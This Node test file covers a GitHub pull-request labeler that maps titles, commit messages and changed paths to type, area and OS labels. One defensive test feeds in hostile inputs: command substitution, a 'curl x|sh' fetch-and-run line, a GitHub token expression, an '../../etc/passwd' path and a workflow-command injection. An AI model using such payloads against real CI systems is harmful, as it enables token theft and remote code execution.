"use strict";
const { test } = require("node:test");
const assert = require("node:assert/strict");
const { LABEL_BY_NAME } = require("./triage-labels.cjs");
const {
  detectTypeLabelFromTitle,
  detectTypeLabelFromCommits,
  areaLabelsFromPaths,
  areaLabelsFromTitle,
  osLabelsFromPaths,
  planPrLabels,
  runPrLabeler,
} = require("./pr-labeler.cjs");

const sorted = (list) => [...list].sort();

test("conventional title prefixes map to type labels", () => {
  assert.equal(detectTypeLabelFromTitle("fix(mobile): keep parentheses on the line"), "bug");
  assert.equal(detectTypeLabelFromTitle("feat(host,mobile,web): inline thread tags"), "enhancement");
  assert.equal(detectTypeLabelFromTitle("docs: lane brief"), "documentation");
  assert.equal(detectTypeLabelFromTitle("chore(deps): bump the cargo-patch group"), "chore");
  assert.equal(detectTypeLabelFromTitle("ci(deps): bump the github-actions-weekly group"), "chore");
  assert.equal(detectTypeLabelFromTitle("refactor!: split host-core"), "chore");
  assert.equal(detectTypeLabelFromTitle("perf(web): virtualize the feed"), "enhancement");
  assert.equal(detectTypeLabelFromTitle("ux(web): steadier composer"), "ux");
});

test("GOAT scope prefixes and leading verbs map to type labels", () => {
  assert.equal(detectTypeLabelFromTitle("mobile: fix iOS V5 native-header top insets"), "bug");
  assert.equal(detectTypeLabelFromTitle("Fix the Pen relay reconnect"), "bug");
  assert.equal(detectTypeLabelFromTitle("Add a fleet admission view"), "enhancement");
  assert.equal(detectTypeLabelFromTitle("web: composer controls v23 — fused model phrase"), null);
  assert.equal(detectTypeLabelFromTitle("Keep the mobile Bots tab loading through a slow first roster read"), null);
  assert.equal(detectTypeLabelFromTitle("constructor: drop legacy"), null);
  assert.equal(detectTypeLabelFromTitle("Fixed"), null);
  assert.equal(detectTypeLabelFromTitle(""), null);
  assert.equal(detectTypeLabelFromTitle(undefined), null);
});

test("commit fallback treats chore as supporting and abstains on a real mix", () => {
  assert.equal(detectTypeLabelFromCommits(["feat(web): composer v23", "docs(devlog): wave 5E", "fix(web): lock Persistent"]), null);
  assert.equal(detectTypeLabelFromCommits(["fix(host): serialize deletion", "test(host): cover it", "chore: fmt"]), "bug");
  assert.equal(detectTypeLabelFromCommits(["Give the roster read a longer budget", "Record the root cause"]), null);
  assert.equal(detectTypeLabelFromCommits(["chore: a", "ci: b"]), "chore");
  assert.equal(detectTypeLabelFromCommits(null), null);
});

test("areas come from changed paths, most specific rule first", () => {
  // #6333: Rust Pen relay scaffold.
  assert.deepEqual(sorted(areaLabelsFromPaths([
    ".github/workflows/ci.yml", "Cargo.lock", "Cargo.toml", "crates/goat2-pen-cli/src/main.rs",
    "crates/goat2-pen-relay/src/lib.rs", "crates/goat2-pen-relay/Cargo.toml", "docs/design/devlog/x.md", "scripts/ci-rust-tests.sh",
  ])), ["area:ci", "area:pen"]);
  // #5917: bot tasks across host, MCP and web.
  assert.deepEqual(sorted(areaLabelsFromPaths([
    "apps/web/src/BotTasks.tsx", "crates/goat2-host-bot/src/a.rs", "crates/goat2-host-core/src/b.rs",
    "crates/goat2-host-mcp-dispatch/src/c.rs", "crates/goat2-host-worktree/src/d.rs",
  ])), ["area:goat-bot", "area:host", "area:mcp", "area:web"]);
  assert.deepEqual(sorted(areaLabelsFromPaths(["crates/goat2-host-cua/src/a.rs", "crates/goat2-phone/src/b.rs", "crates/goat2-fleet/src/c.rs", "crates/goat2-host-memory/src/d.rs", "crates/goat2-engine-acp/src/e.rs"])),
    ["area:cua", "area:fleet", "area:memory", "area:phone-use", "area:providers"]);
  assert.deepEqual(sorted(areaLabelsFromPaths(["native/goat-pen-rs/scripts/build-goat-pen-rs.sh"])), ["area:mobile", "area:pen"]);
  assert.deepEqual(areaLabelsFromPaths(["scripts/release/publish-release.ts", ".github/workflows/goat2-release.yml"]), ["area:release"]);
  assert.deepEqual(areaLabelsFromPaths(["apps/desktop/src/main.ts"]), ["area:desktop"]);
  assert.deepEqual(areaLabelsFromPaths(["pen/internal/daemon/clients.go"]), ["area:pen"]);
});

test("dependency manifests and docs alone add no area", () => {
  assert.deepEqual(areaLabelsFromPaths(["Cargo.lock"]), []);
  assert.deepEqual(areaLabelsFromPaths(["apps/desktop/package.json", "apps/web/package.json", "pnpm-lock.yaml", "tools/oxlint-plugin-goat2/package.json"]), []);
  assert.deepEqual(areaLabelsFromPaths(["pen/go.sum"]), []);
  assert.deepEqual(areaLabelsFromPaths(["docs/design/devlog/a.md", "README.md"]), []);
});

test("title scopes add areas", () => {
  assert.deepEqual(sorted(areaLabelsFromTitle("feat(host,mobile,web): inline thread tags")), ["area:host", "area:mobile", "area:web"]);
  assert.deepEqual(areaLabelsFromTitle("Bot Home: show the loading state"), ["area:goat-bot"]);
  assert.deepEqual(areaLabelsFromTitle("Rust Pen relay P3-0: scaffold goat2-pen-relay"), ["area:pen"]);
  assert.deepEqual(areaLabelsFromTitle("chore(deps): bump"), []);
  assert.deepEqual(areaLabelsFromTitle("Classify Antigravity errors as usage limits"), []);
});

test("OS labels come from platform path segments", () => {
  assert.deepEqual(osLabelsFromPaths(["scripts/release/windows-signing.ts", "pen/install/install.ps1"]), ["os:windows"]);
  assert.deepEqual(osLabelsFromPaths(["scripts/release/package-mac-release.ts"]), ["os:macos"]);
  assert.deepEqual(osLabelsFromPaths(["scripts/release/linux-desktop-wrapper.test.ts", "pen/install/pen.service"]), ["os:linux"]);
  assert.deepEqual(sorted(osLabelsFromPaths(["native/ios/Packages/GoatMobileKit/Package.swift", "apps/mobile-android/app/src/main/java/si/goat/mobile/MainActivity.kt"])), ["os:android", "os:ios"]);
  assert.deepEqual(osLabelsFromPaths(["apps/web/src/Machines.tsx", "crates/goat2-host/src/windowing.rs"]), []);
});

test("planPrLabels syncs a bot-owned type and adds areas", () => {
  const plan = planPrLabels({
    title: "fix(mobile): keep parentheses on the line of a long thread-link pill",
    files: ["apps/mobile-ios/Sources/ThreadPill.swift", "scripts/check-x.ts"],
    currentLabels: ["enhancement", "ci:mobile"],
    events: [{ event: "labeled", label: { name: "enhancement" }, actor: { login: "github-actions[bot]" } }],
  });
  assert.equal(plan.type, "bug");
  assert.deepEqual(sorted(plan.add), ["area:ci", "area:mobile", "bug", "os:ios"]);
  assert.deepEqual(plan.remove, ["enhancement"]);
  const again = planPrLabels({ title: "fix(mobile): keep parentheses", files: ["apps/mobile-ios/Sources/ThreadPill.swift", "scripts/check-x.ts"], currentLabels: ["ci:mobile", ...plan.add], events: [] });
  assert.deepEqual(again.add, []);
  assert.deepEqual(again.remove, []);
});

test("planPrLabels never overrides a human type choice and never removes areas", () => {
  const plan = planPrLabels({
    title: "fix(web): x",
    files: ["apps/web/src/a.tsx"],
    currentLabels: ["enhancement", "area:desktop"],
    events: [{ event: "labeled", label: { name: "enhancement" }, actor: { login: "maintainer" } }],
  });
  assert.deepEqual(plan.add, ["area:web"]);
  assert.deepEqual(plan.remove, []);
  assert.deepEqual(plan.skippedGroups, ["type"]);
});

test("type falls back to commits, then to a docs-only change", () => {
  assert.equal(planPrLabels({ title: "stack 3/5: carry", files: ["crates/goat2-host/src/a.rs"], commitMessages: ["fix(host): a\n\nbody", "test(host): b"] }).type, "bug");
  assert.equal(planPrLabels({ title: "Lane notes", files: ["docs/lanes/PART1.md", "AGENTS.md"] }).type, "documentation");
  const none = planPrLabels({ title: "web: composer controls v23", files: ["apps/web/src/a.tsx"], currentLabels: ["bug"], commitMessages: ["feat(web): a", "fix(web): b"] });
  assert.equal(none.type, null);
  assert.deepEqual(none.remove, []);
});

test("hostile PR titles and paths yield taxonomy labels only", () => {
  const plan = planPrLabels({
    title: "fix($(id)): " + "\x60curl x|sh\x60" + " \${{ github.token }}",
    files: ["apps/web/$(id).tsx", "../../etc/passwd", "a\nb", "x".repeat(5000)],
    commitMessages: ["::set-output name=a::b"],
  });
  for (const label of [...plan.add, ...plan.remove]) assert.ok(LABEL_BY_NAME.has(label), label);
});

function fakeGithub({ pr, files, commits = [], events = [], eventsSeq, existingLabels = [], removeStatus }) {
  const calls = { created: [], added: [], removed: [], info: [], addCalls: 0 };
  let eventReads = 0;
  const known = new Set(existingLabels);
  const github = {
    paginate: async (fn, params) => (await fn(params)).data,
    rest: {
      pulls: {
        get: async () => ({ data: pr }),
        listFiles: async () => ({ data: files.map((filename) => ({ filename })) }),
        listCommits: async () => ({ data: commits.map((message) => ({ commit: { message } })) }),
      },
      issues: {
        listEvents: async () => ({ data: eventsSeq ? eventsSeq[Math.min(eventReads++, eventsSeq.length - 1)] : events }),
        getLabel: async ({ name }) => {
          if (known.has(name)) return { data: { name } };
          const err = new Error("Not Found");
          err.status = 404;
          throw err;
        },
        createLabel: async (label) => { calls.created.push(label); known.add(label.name); return { data: label }; },
        addLabels: async ({ labels }) => { calls.addCalls++; calls.added.push(...labels); return { data: [] }; },
        removeLabel: async ({ name }) => {
          if (removeStatus) { const err = new Error("gone"); err.status = removeStatus; throw err; }
          calls.removed.push(name);
          return { data: [] };
        },
      },
    },
  };
  return { github, core: { info: (msg) => calls.info.push(msg) }, calls };
}

const context = { repo: { owner: "goat-si", repo: "goat" }, payload: { pull_request: { number: 12, title: "docs: stale payload title" } } };

test("runPrLabeler uses the live title and file list and applies the plan", async () => {
  const pr = { number: 12, title: "fix(mobile): pill wraps", labels: [{ name: "chore" }] };
  const { github, core, calls } = fakeGithub({ pr, files: ["apps/mobile-ios/Sources/Pill.swift", "apps/mobile-ios/SupportingFiles/Info.plist"], events: [{ event: "labeled", label: { name: "chore" }, actor: { login: "github-actions[bot]" } }], existingLabels: ["bug", "area:mobile"] });
  await runPrLabeler({ github, core, context });
  assert.deepEqual(sorted(calls.added), ["area:mobile", "bug", "os:ios"]);
  assert.equal(calls.addCalls, 1, "every label goes in one call");
  assert.deepEqual(calls.removed, ["chore"]);
  assert.deepEqual(calls.created.map((l) => l.name), ["os:ios"]);
});

test("runPrLabeler tolerates a label removed concurrently and rethrows other errors", async () => {
  const pr = { number: 12, title: "fix(web): a", labels: [{ name: "chore" }] };
  const gone = fakeGithub({ pr, files: ["apps/web/src/a.tsx"], events: [{ event: "labeled", label: { name: "chore" }, actor: { login: "github-actions[bot]" } }], existingLabels: ["bug", "area:web"], removeStatus: 404 });
  await runPrLabeler({ github: gone.github, core: gone.core, context });
  assert.deepEqual(sorted(gone.calls.added), ["area:web", "bug"]);
  const denied = fakeGithub({ pr, files: ["apps/web/src/a.tsx"], events: [{ event: "labeled", label: { name: "chore" }, actor: { login: "github-actions[bot]" } }], existingLabels: ["bug", "area:web"], removeStatus: 403 });
  await assert.rejects(runPrLabeler({ github: denied.github, core: denied.core, context }), /gone/);
});

test("runPrLabeler makes no write when nothing changes", async () => {
  const pr = { number: 12, title: "fix(web): a", labels: [{ name: "bug" }, { name: "area:web" }] };
  const { github, core, calls } = fakeGithub({ pr, files: ["apps/web/src/a.tsx"] });
  await runPrLabeler({ github, core, context });
  assert.deepEqual([calls.added, calls.removed, calls.created], [[], [], []]);
});

test("a type label of unknown origin is never removed", () => {
  const noHistory = planPrLabels({ title: "fix(web): a", files: ["apps/web/src/a.tsx"], currentLabels: ["enhancement"], events: [] });
  assert.deepEqual(noHistory.remove, []);
  assert.deepEqual(noHistory.add, ["area:web"]);
  // A ghost actor counts as a person: the whole type group is left alone.
  const ghost = planPrLabels({ title: "fix(web): a", files: [], currentLabels: ["enhancement"], events: [{ event: "labeled", label: { name: "enhancement" }, actor: null }] });
  assert.deepEqual([ghost.add, ghost.remove, ghost.skippedGroups], [["area:web"], [], ["type"]]);
});

test("a person's label change between the first read and the write wins", async () => {
  const pr = { number: 12, title: "fix(web): a", labels: [{ name: "chore" }] };
  const human = [{ event: "labeled", label: { name: "chore" }, actor: { login: "github-actions[bot]" } }, { event: "unlabeled", label: { name: "chore" }, actor: { login: "maintainer" } }, { event: "labeled", label: { name: "chore" }, actor: { login: "maintainer" } }];
  const { github, core, calls } = fakeGithub({ pr, files: ["apps/web/src/a.tsx"], eventsSeq: [[{ event: "labeled", label: { name: "chore" }, actor: { login: "github-actions[bot]" } }], human], existingLabels: ["bug", "area:web"] });
  await runPrLabeler({ github, core, context });
  assert.deepEqual(calls.removed, []);
  assert.deepEqual(calls.added, ["area:web"]);
});

test("the replacement type is added before the stale one is removed", async () => {
  const order = [];
  const pr = { number: 12, title: "fix(web): a", labels: [{ name: "chore" }] };
  const { github, core } = fakeGithub({ pr, files: ["apps/web/src/a.tsx"], events: [{ event: "labeled", label: { name: "chore" }, actor: { login: "github-actions[bot]" } }], existingLabels: ["bug", "area:web"] });
  const add = github.rest.issues.addLabels, remove = github.rest.issues.removeLabel;
  github.rest.issues.addLabels = async (p) => { order.push("add"); return add(p); };
  github.rest.issues.removeLabel = async (p) => { order.push("remove"); return remove(p); };
  await runPrLabeler({ github, core, context });
  assert.deepEqual(order, ["add", "remove"]);
});

test("truncated file or commit lists turn the fallbacks off", () => {
  const docs = { title: "Lane notes", files: ["docs/a.md"] };
  assert.equal(planPrLabels({ ...docs, filesComplete: false }).type, null);
  const commits = { title: "stack 3/5: carry", files: ["crates/goat2-host/src/a.rs"], commitMessages: ["fix(host): a"] };
  assert.equal(planPrLabels({ ...commits, commitsComplete: false }).type, null);
  assert.equal(planPrLabels(commits).type, "bug");
});

test("runPrLabeler marks lists GitHub truncated as incomplete", async () => {
  const pr = { number: 12, title: "Lane notes", labels: [], changed_files: 3001 };
  const { github, core, calls } = fakeGithub({ pr, files: ["docs/a.md"] });
  await runPrLabeler({ github, core, context });
  assert.deepEqual(calls.added, []);
});
